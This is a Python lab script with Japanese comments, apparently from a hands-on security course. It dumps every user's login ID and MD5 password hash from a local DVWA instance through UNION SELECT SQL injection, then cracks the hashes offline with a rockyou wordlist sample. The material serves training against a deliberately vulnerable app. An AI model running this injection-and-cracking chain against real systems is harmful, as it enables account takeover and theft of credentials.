"""
Part 4: SQL Injection (UNION SELECT) で全ユーザーのログインID・パスワードを
特定するデモ。

Part 2 (enumerate_and_spray.py) では、氏名から命名規則でログインIDを推測する
方法で、5アカウント中3つ(admin, gordonb, pablo)しか見つけられませんでした。
ニックネーム由来の1337とsmithyは、推測ロジックの限界で発見できませんでした。

SQL Injectionを使えば、そんな推測は不要です。vulnerabilities/sqli/ のクエリは
本来 `SELECT first_name, last_name FROM users WHERE user_id = '$id'` としか
組み立てられていませんが、UNION SELECTで割り込んで、代わりに `user, password`
列を直接返させます。これで5アカウント全員のログインIDとパスワードのMD5ハッシュが
一度に手に入ります(dvwa_client.py の dump_users_via_sqli() を参照)。

MD5ハッシュそのものはパスワードとして使えないので、最後にワードリストへ
総当たり(オフラインでのハッシュクラック)をかけ、平文パスワードを復元します。
DBへの通信が要らないぶん、Brute Forceよりずっと高速です。

実行方法は handson/README.md を参照してください。
"""

import hashlib
import sys
from pathlib import Path

from dvwa_client import DvwaClient

BASE_URL = "http://host.docker.internal:4280"
DEFAULT_WORDLIST_PATH = Path(__file__).parent / "wordlists" / "rockyou-sample.txt"


def load_wordlist(path):
    lines = Path(path).read_text(encoding="utf-8", errors="ignore").splitlines()
    return [line for line in lines if line and not line.startswith("#")]


def crack_md5(target_hash, wordlist):
    for candidate in wordlist:
        if hashlib.md5(candidate.encode()).hexdigest() == target_hash:
            return candidate
    return None


def main():
    wordlist_path = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_WORDLIST_PATH
    wordlist = load_wordlist(wordlist_path)

    client = DvwaClient(BASE_URL)

    print("[*] admin/password でログインし、セッションを確立します...")
    client.login("admin", "password")
    client.set_security_level("low")

    print("[*] SQL Injection (UNION SELECT) で users テーブルを直接ダンプします...")
    rows = client.dump_users_via_sqli()
    print(f"[*] {len(rows)}件のアカウントを取得しました。")

    print(f"[*] 取得したMD5ハッシュを、ワードリスト({len(wordlist)}件)でクラックします...")
    cracked = 0
    for username, password_hash in rows:
        plain = crack_md5(password_hash, wordlist)
        if plain is not None:
            cracked += 1
            print(f"[+] {username:10s} : {plain}  (md5={password_hash})")
        else:
            print(f"[-] {username:10s} : クラックできず  (md5={password_hash})")

    print(f"\n[*] {len(rows)}アカウント中 {cracked}アカウントのパスワードを特定しました。")


if __name__ == "__main__":
    main()
